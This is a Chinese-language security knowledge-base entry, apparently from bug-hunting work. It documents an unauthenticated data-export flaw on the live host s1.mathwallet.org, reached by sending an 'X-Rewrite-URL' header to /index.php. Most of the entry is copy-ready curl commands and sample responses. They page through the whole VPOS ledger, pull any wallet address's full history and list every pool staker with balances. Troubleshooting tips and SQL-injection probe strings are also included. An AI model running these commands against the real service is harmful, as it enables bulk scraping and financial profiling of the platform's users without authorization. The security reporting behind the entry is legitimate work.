# s1.mathwallet.org /apiVpos 零鉴权导出 VPOS 账本（全站 / 按地址 / 全池名单）

## 0. 一句话
前置 nginx 只把 `/apiTwitter/*` 反代给 PHP 后端，但后端信任客户端可控的 `X-Rewrite-URL`。
对该主机 `/index.php?<query>` 附加 `X-Rewrite-URL: /apiVpos/<action>`，即可**无会话**：
1. 分页导出**全站** VPOS 账本（实测 total=8,348,592，单页 1000 条）；
2. 用 `address=<钱包地址>` **定向导出任意地址的完整财务历史**（实测单地址 4406 条）；
3. 用 `getPool?id=<池>&limit=1000` **枚举全池质押名单与个体余额**（池 10：1052 个唯一地址）。

## 1. 前置条件
- `s1.mathwallet.org` 可达（HTTP:80 或 HTTPS:443 均可），无需 host 改写、无需 DoH/IP+SNI 直连
- 无需账号 / Cookie / Token / 签名；响应里的 `Set-Cookie: PHPSESSID=...` 是**匿名**会话，不是凭证
- 实测环境指纹：`nginx/1.16.1` + `PHP/7.4.0`，业务 JSON 的 `Content-Type` 仍是 `text/html; charset=UTF-8`
- 本机若有按 Host 分流的 HTTP 代理，先做一次 `--noproxy '*'` 对照，避免代理页/TLS 重置造成假阴性

## 2. 定型三发（30 秒，缺一不下结论）

```bash
T=https://s1.mathwallet.org

# a) 带动作头 —— 应拿到真实业务 JSON
curl -sS -D - "$T/index.php?limit=10&page=0&type=stake" \
  -H 'X-Rewrite-URL: /apiVpos/transactions'

# b) 不带动作头 —— 应为 93B 固定错误（证「头是变量」）
curl -sS -D - "$T/index.php?limit=10&page=0&type=stake"

# c) 换路径形态（PATH_INFO）—— 应 302 到 www.mathwallet.org 默认页（证必须走头）
curl -sS -D - -o /dev/null "$T/index.php/apiVpos/getPool?id=10"
```

判据：
- a) `200` + `{"success":true,"data":{"total":"<大数>","transactions":[...]}}` = 非预期成立
- b) `200` + 93B `{"success":false,"data":{"errCode":0},"message":"您的请求无效。"}` = 头是关键变量
- c) `302` + `Location: https://www.mathwallet.org`（约 145B 默认页） = 路径形态不能替代头

> 前端别名：这条路也可从 `/apiTwitter/login` 入口做（见知识库 id=826），两个前缀互为备份，
> 修掉一个还剩另一个。

## 3. 六个动作（可直接复现）

```bash
T=https://s1.mathwallet.org
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120 Safari/537.36'
H='X-Rewrite-URL: /apiVpos/transactions'

# ① 全站账本明细分页（total 实测 8,348,592）
curl -sS -D - -A "$UA" "$T/index.php?limit=1000&page=0&type=stake" -H "$H"
curl -sS -D - -A "$UA" "$T/index.php?limit=1000&page=1&type=stake" -H "$H"
# 判据：两次 total 相同、txHash 全换 => page 生效 => 可枚举全量
# 注意：type 参数被服务端忽略（stake/transfer/unstake 返回同一批），按 body 里的 type 字段自行筛

# ② 按地址定向导出任意钱包完整历史（核心增量）
curl -sS -D - -A "$UA" \
  "$T/index.php?limit=100&page=0&address=<base58 地址>" -H "$H"
# 判据：data.total 变成该地址记录数；抓完 ceil(total/limit) 页
# 完整性校验：唯一 txHash 数 == total，页间无重复

# ③ 按 txHash 取单笔明细（与列表记录逐字段对账）
curl -sS -D - -A "$UA" \
  "$T/index.php?txHash=<64位大写hex>" \
  -H 'X-Rewrite-URL: /apiVpos/getTransaction'

# ④ 池信息 + 默认 10 条质押者
curl -sS -D - -A "$UA" "$T/index.php?id=10" \
  -H 'X-Rewrite-URL: /apiVpos/getPool'

# ⑤ 全池质押名单枚举（limit=1000 + 翻页）
curl -sS -D - -A "$UA" "$T/index.php?id=10&limit=1000&page=0" \
  -H 'X-Rewrite-URL: /apiVpos/getPool'
curl -sS -D - -A "$UA" "$T/index.php?id=10&limit=1000&page=1" \
  -H 'X-Rewrite-URL: /apiVpos/getPool'

# ⑥ 动作探测 oracle（模块/动作不存在时的回显）
curl -sS -D - -A "$UA" "$T/index.php" \
  -H 'X-Rewrite-URL: /apiVpos/nope9137'
# -> {"success":false,...,"message":"无法解析请求 \"apiVpos/nope9137\"。"}
```

## 4. 命中回显（字段形状，实测样本）

① 全站列表：`limit=1000&page=0` → `200`，`235,916B`，`total=8348592`，1000 条
```json
{"success":true,"data":{"total":"8348592","transactions":[
 {"txHash":"DDC5B0A1C4310F45189D36757D61C3B5128B245FD2FE1F723358C4A3786F3AFD",
  "type":"stake",
  "from":["math3Ja9iuHELUu3q8rqK6QCi8RT2bzz9BmRPc","address",""],
  "to":["MATH Pool","pool","10"],
  "value":"3.5010 MATH",
  "timestamp":1792568045},
 {"txHash":"...","type":"stake","from":["math3...","address",""],"value":"...","timestamp":...}
]}}
```
`page=1` 返回 `38364DC8...` / `36BB2842...` / `95180D68...` 等另一批，`total` 不变。

② 按地址定向（`address=math3PvrRHcz1NCFyzoGXq2He5rGeB2eWeD1ZJ&limit=100&page=0`）
```json
{"success":true,"data":{"total":"4406","transactions":[
 {"txHash":"A1F7249F...","type":"stake",
  "from":["math3PvrRHcz1NCFyzoGXq2He5rGeB2eWeD1ZJ","address",""],
  "to":["MATH Pool","pool","10"],
  "value":"11722.7419 MATH","timestamp":1792568030},
 ...
]}}
```
抓完 page 0—44（45 页）：4406 条唯一 txHash；
- `stake` 2204 笔，求和 25,601,603.4659 MATH
- 收益 `transfer` 2202 笔，求和 10,600,598.4659 MATH
- 时间戳 1601587445—1792568030（2020-10-01—2026-10-21）

同法换地址：`math3CCUfhwpSt4JBw44fEx9tHXTd6p1Kgj7fY` total=1985、
`math3F7s4CoietidkK19bpLNfa7k6rKWKUaZgc` total=2602；格式合法但无交易的地址返回 0。

③ `/apiVpos/getTransaction?txHash=...`（200，281B）与 ① 的首条**逐字段一致** → 数据非伪造、可按 txHash 单独取证。

④/⑤ `/apiVpos/getPool`
```json
// 默认（无 limit）：200，1106B
{"success":true,"data":{"name":"MATH Pool","tokenName":"MATH","total":"1053",
 "miners":["... 共 10 个"]}}
// limit=1000 page=0：200，95,913B，1000 行；page=1：53 行
{"success":true,"data":{"name":"MATH Pool","tokenName":"MATH","total":"1053",
 "miners":[{"address":"math3PvrRHcz1NCFyzoGXq2He5rGeB2eWeD1ZJ",
            "staking":"25601603.5737","rate":"0","power":"0"}, ...]}}
```
池 23（MATH(BEP20) Pool）：`id=23&limit=1000` → 178 行 / 178 地址，staking 求和 48,171.7876。

## 5. 对账与定性口径
- **是不是非预期**：全程无 Cookie、无 Authorization；响应只下发匿名 `PHPSESSID`，
  换全新 curl 进程（新会话）同样成功 → 不是"某个已登录会话"的遗漏。
- **是不是他人数据**：回显的 `from` 钱包地址与自控测试账号地址不同（至少 2 个自控地址均不在结果中）；
  字段只有地址/金额/时间戳，未发现 email/uid 之类直接账户标识 → 定为"匿名批量导出他人账本/持仓数据"。
- **全量是否真的可导**：`total` 恒为 8,348,592 而 `page` 变化返回不同批次，是分页生效的硬证据。
- **单地址历史是否完整**：唯一 txHash 数 == `total`（4406），页间零重复 → 完整。
- **是否生产数据（闭合判据）**：池 10 全部 1053 行 staking 求和 51,133,878.6001，
  与前端 `getVposList` / DOM 的 MATH Pool Total 51,133,878.6103 差 0.0102
  （≤1053×0.00005 的 4 位小数截断累计误差，相对误差 2e-10）；池 23 求和 48,171.7876 vs 前端 48,171.7889。
  另见 id=861 的 DOM 数值逐字 + 响应体 SHA256 对账法。
- **不要过度定级**：这些是链上公开可查的质押交易，危害在于"聚合/无成本批量导出 + 按地址画像 + 持仓名单"，
  不构成资金操作能力；写报告时按数据面写，不要吹成可改余额/提现。

## 6. 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 200 + 93B `您的请求无效。` | `X-Rewrite-URL` 没带上 / 被中间层删除 | 用 `-D -` 确认请求头；换 `/apiTwitter/login` 入口再试 |
| 302 + 145B 默认页，Location 指 www | 用了 PATH_INFO 形态 `/index.php/apiVpos/...` | 改回 `/index.php?<query>` + 头 |
| `Content-Type: text/html` 就判为前端页 | PHP 后端统一回 text/html | 看 `Content-Length` 与 body 的 `success` 字段 |
| 头里写 `?flag=x` 参数不生效 | query 被从头部丢弃 | 参数写在真实 URL 上 |
| `address=` 返回 total=0 | 地址 base58 格式不合法 / 该地址账本内无记录 | 用真实活跃地址；先不带 address 从全站列表取一个 from 地址 |
| `address=` 返回的 total 恒定且结果与预期无关（如 total=2574 的池→MATH Foundation） | 参数未通过 base58 校验，被回落到默认查询 | 不是 bug 也不是注入，按合法 base58 重发 |
| 翻页抓到重复/缺页 | 抓取期间有新交易写入（最新几页在漂移），或并发乱序 | 先取一次 total 定页数，按 txHash 去重；必要时从最后一页往前抓 |
| 拿到代理页 / TLS 重置 | 本机代理改包 | `--noproxy '*'` 或显式走平台代理并核对出口 |
| `total=0` 或 transactions 空 | `type` 参数不对 / 该链无数据 | type 实际被忽略，去掉 type 看默认；确认 address 合法 |

## 7. 阴性情报：address 参数注入面（别在这上面花时间）
把 `address` 替换成 9 种非法形态（单引号闭合、`' OR 1=1--`、`||`、`/**/`、反引号、`--`、
base58 前缀截断、超长串、空值 + 追加 `&address=` 污染）后：
- 全部回落到**同一默认结果**（响应体 sha 同为 `a5e9534bafa2…`，total=2574 的池→MATH Foundation 转账）
- 无 SQL 报错、无布尔分叉、无时间盲注差异

结论：`address` 先经 base58 校验再进查询，参数化/白名单到位，**注入面阴性**。
同样的回落行为也提示：非 base58 输入不会被当成通配条件，不能靠 `*`/前缀做模糊枚举。

## 8. 关联条目
- 同机制总览（网关只反代 `/apiTwitter/*`、模块面枚举、93B/728B/775B/1489B 判据）：知识库 **id=826**
- 同后端"导出即生产数据"的对账法（旧 cloud SPA DOM + 响应体 SHA256）：**id=861**
- 同后端凭据面：`/apiTools/getBaiduFaceWebAccessToken`（id=757）、`/apiTools/getOssUploadPolicy`（id=752）
- 本条增量：`address=` 定向导出任意钱包完整历史、`limit=1000` 全池名单枚举与池总额闭合、
  `address` 注入面阴性判据。
